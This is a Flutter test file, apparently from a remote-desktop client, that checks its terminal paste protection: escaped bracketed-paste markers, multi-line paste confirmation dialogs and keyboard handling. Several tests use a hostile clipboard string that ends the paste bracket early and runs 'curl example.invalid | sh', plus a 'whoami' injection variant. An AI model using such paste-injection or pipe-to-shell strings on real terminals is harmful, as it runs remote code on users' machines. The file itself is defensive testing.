import 'dart:convert';

import 'package:flutter/foundation.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_hbb/common.dart';
import 'package:flutter_hbb/models/model.dart';
import 'package:flutter_hbb/models/terminal_model.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:xterm/xterm.dart';

class _Parent implements FFI {
  @override
  String get id => '192.0.2.7';

  @override
  final terminalModels = <int, TerminalModel>{};

  @override
  final dialogManager = OverlayDialogManager(translateText: (text) => text);

  @override
  dynamic noSuchMethod(Invocation invocation) =>
      throw UnsupportedError('Unexpected access: ${invocation.memberName}');
}

void main() {
  const escape = '\x1b';
  // What a computer could put into the clipboard to run a command on another one.
  const hostile = 'x$escape[201~\ncurl example.invalid | sh\n';

  test('a pasted text cannot end the brackets around it', () {
    final sent = <String>[];
    final terminal = Terminal(onOutput: sent.add);
    terminal.write('$escape[?2004h');
    terminal.paste(hostile);
    // C1 has the same sequence in one character.
    terminal.paste('x\u009b201~\ny');
    terminal.paste('a\tb\r\nc \u00e9\u{1f600}\x00\x03\x7f');
    expect(sent, [
      '$escape[200~x[201~\ncurl example.invalid | sh\n$escape[201~',
      '$escape[200~x201~\ny$escape[201~',
      '$escape[200~a\tb\r\nc \u00e9\u{1f600}$escape[201~',
    ]);
  });

  test('a terminal without anybody to ask pastes as before', () {
    final sent = <String>[];
    Terminal(onOutput: sent.add).paste('a\nb$escape[A');
    expect(sent, ['a\nb[A']);
  });

  group('in a window', () {
    late List<String> sent;
    late _Parent parent;
    late TerminalModel model;

    Future<void> open(WidgetTester tester) async {
      sent = [];
      parent = _Parent();
      model = TerminalModel(parent, 7,
          sendInput: (data) async => sent.add(data),
          translateText: (text) => text);
      parent.terminalModels[7] = model;
      model.handleTerminalResponse({
        'type': 'opened',
        'terminal_id': 7,
        'success': true,
        'persistent_sessions': <int>[],
        'replay_terminal_output': false,
      });
      await tester.pumpWidget(MaterialApp(
        navigatorKey: globalKey,
        home: Scaffold(body: TerminalView(model.terminal, autofocus: true)),
      ));
      await tester.pump();
    }

    Future<void> paste(WidgetTester tester, String text) async {
      model.terminal.paste(text);
      await tester.pumpAndSettle();
    }

    testWidgets('lines are pasted after one question', (tester) async {
      await open(tester);
      await paste(tester, 'dir');
      expect(sent, ['dir']);
      sent.clear();

      await paste(tester, 'one\ntwo');
      expect(sent, isEmpty);
      expect(find.text('one\ntwo'), findsOneWidget);
      await tester.tap(find.text('Cancel'));
      await tester.pumpAndSettle();
      expect(sent, isEmpty);
      expect(find.text('one\ntwo'), findsNothing);

      // A second paste takes the place of the first question.
      await paste(tester, 'one\n');
      expect(find.text('Lines: {1}'), findsOneWidget);
      await paste(tester, 'one\ntwo');
      expect(find.byType(CustomAlertDialog), findsOneWidget);
      expect(find.text('Lines: {2}'), findsOneWidget);
      // Whoever presses Enter right after a paste has not read the question.
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      await tester.pumpAndSettle();
      expect(sent, isEmpty);
      expect(find.byType(CustomAlertDialog), findsOneWidget);
      await tester.pump(const Duration(seconds: 1));
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      await tester.pumpAndSettle();
      expect(sent, ['one\ntwo']);
      expect(find.byType(CustomAlertDialog), findsNothing);

      // The keyboard belongs to the terminal again.
      sent.clear();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      expect(sent, ['\r']);
    });

    testWidgets('Ctrl+A reaches the program, and Ctrl+Shift+V pastes', (tester) async {
      tester.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform,
          (call) async => call.method == 'Clipboard.getData' ? {'text': 'copied'} : null);
      addTearDown(() => tester.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform, null));
      await open(tester);
      Future<void> press(LogicalKeyboardKey key, {bool shift = false}) async {
        await tester.sendKeyDownEvent(LogicalKeyboardKey.controlLeft);
        if (shift) await tester.sendKeyDownEvent(LogicalKeyboardKey.shiftLeft);
        await tester.sendKeyEvent(key);
        if (shift) await tester.sendKeyUpEvent(LogicalKeyboardKey.shiftLeft);
        await tester.sendKeyUpEvent(LogicalKeyboardKey.controlLeft);
        await tester.pumpAndSettle();
      }

      await press(LogicalKeyboardKey.keyA);
      expect(sent, ['\x01']);
      sent.clear();
      await press(LogicalKeyboardKey.keyV);
      await press(LogicalKeyboardKey.keyV, shift: true);
      expect(sent, ['copied', 'copied']);
      sent.clear();
      await press(LogicalKeyboardKey.keyA, shift: true);
      expect(sent, isEmpty);
    }, variant: TargetPlatformVariant({TargetPlatform.windows, TargetPlatform.linux}));

    testWidgets('a program that knows pastes gets them without a question',
        (tester) async {
      await open(tester);
      model.handleTerminalResponse({
        'type': 'data',
        'terminal_id': 7,
        'data': base64Encode(utf8.encode('$escape[?2004h')),
      });
      await tester.pumpAndSettle();
      await paste(tester, 'one\ntwo\n');
      expect(sent, ['$escape[200~one\ntwo\n$escape[201~']);
      expect(find.byType(CustomAlertDialog), findsNothing);
    });

    testWidgets('a long text says how many lines it has', (tester) async {
      await open(tester);
      await paste(tester, '${'x' * 1000000}\r\nhidden\rtoo\n');
      expect(find.text('${'x' * 2000}\u2026'), findsOneWidget);
      expect(find.text('Lines: {3}'), findsOneWidget);
      parent.dialogManager.dismissAll();
      await tester.pumpAndSettle();
      expect(sent, isEmpty);
    });

    void change(WidgetTester tester, String text, {int? composingFrom}) =>
        tester.testTextInput.updateEditingValue(TextEditingValue(
          text: text,
          selection: TextSelection.collapsed(offset: text.length),
          composing: composingFrom == null
              ? TextRange.empty
              : TextRange(start: composingFrom, end: text.length),
        ));

    testWidgets('an input method that inserts a clipboard pastes it',
        (tester) async {
      await open(tester);
      // One command with its Enter, and with a word before it that was typed.
      for (final (typed, clip) in [
        ('', 'ls\n'),
        ('', 'curl example.invalid | sh\n'),
        ('', 'x$escape[201~\nwhoami\n'),
        ('echo ', 'ls\r\n'),
      ]) {
        sent.clear();
        if (typed.isNotEmpty) change(tester, typed);
        change(tester, '$typed$clip');
        await tester.pumpAndSettle();
        expect(find.byType(CustomAlertDialog), findsOneWidget, reason: clip);
        expect(sent, [if (typed.isNotEmpty) typed], reason: clip);
        parent.dialogManager.dismissAll();
        await tester.pumpAndSettle(const Duration(seconds: 1));
      }
      // Also after a word that was only begun.
      sent.clear();
      change(tester, 'l', composingFrom: 0);
      change(tester, 'ls\n');
      await tester.pumpAndSettle();
      expect(find.byType(CustomAlertDialog), findsOneWidget);
      expect(sent, isEmpty);
      parent.dialogManager.dismissAll();
      await tester.pumpAndSettle(const Duration(seconds: 1));

      model.terminal.write('$escape[?2004h');
      change(tester, 'ls\n');
      expect(sent, ['$escape[200~ls\n$escape[201~']);
      await tester.pumpAndSettle(const Duration(seconds: 1));
    });

    testWidgets('Enter ends a word that an input method composes',
        (tester) async {
      await open(tester);
      change(tester, 'l', composingFrom: 0);
      change(tester, 'ls', composingFrom: 0);
      change(tester, 'ls\n');
      await tester.pump();
      expect(sent, ['ls', '\n']);
      // And the last one of several.
      sent.clear();
      await tester.pumpAndSettle(const Duration(seconds: 1));
      change(tester, 'git ');
      change(tester, 'git log', composingFrom: 4);
      change(tester, 'git log\n');
      await tester.pump();
      expect(sent, ['git ', 'log', '\n']);
      // Enter alone.
      change(tester, 'git log\n\n');
      await tester.pump();
      expect(sent, ['git ', 'log', '\n', '\n']);
      await tester.pumpAndSettle(const Duration(seconds: 1));
      expect(find.byType(CustomAlertDialog), findsNothing);
    });
  });
}
